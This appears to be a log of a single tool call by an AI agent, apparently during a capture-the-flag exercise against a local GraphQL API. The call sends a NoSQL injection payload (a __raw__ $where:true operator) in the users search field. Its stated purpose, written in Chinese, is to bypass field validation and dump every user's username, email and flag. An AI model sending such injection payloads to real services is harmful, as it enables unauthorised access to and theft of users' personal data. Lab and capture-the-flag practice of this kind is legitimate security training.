# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 __raw__ $where:true 绕过字段校验拉取集合内全部文档，确认是否存在前 5 条之外的隐藏用户或带 flag 的文档","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"true\\\\\\\"}}\\\", options: \\\"{\\\\\\\"limit\\\\\\\": 100}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"identifier":"raw_where_all_docs"}
```

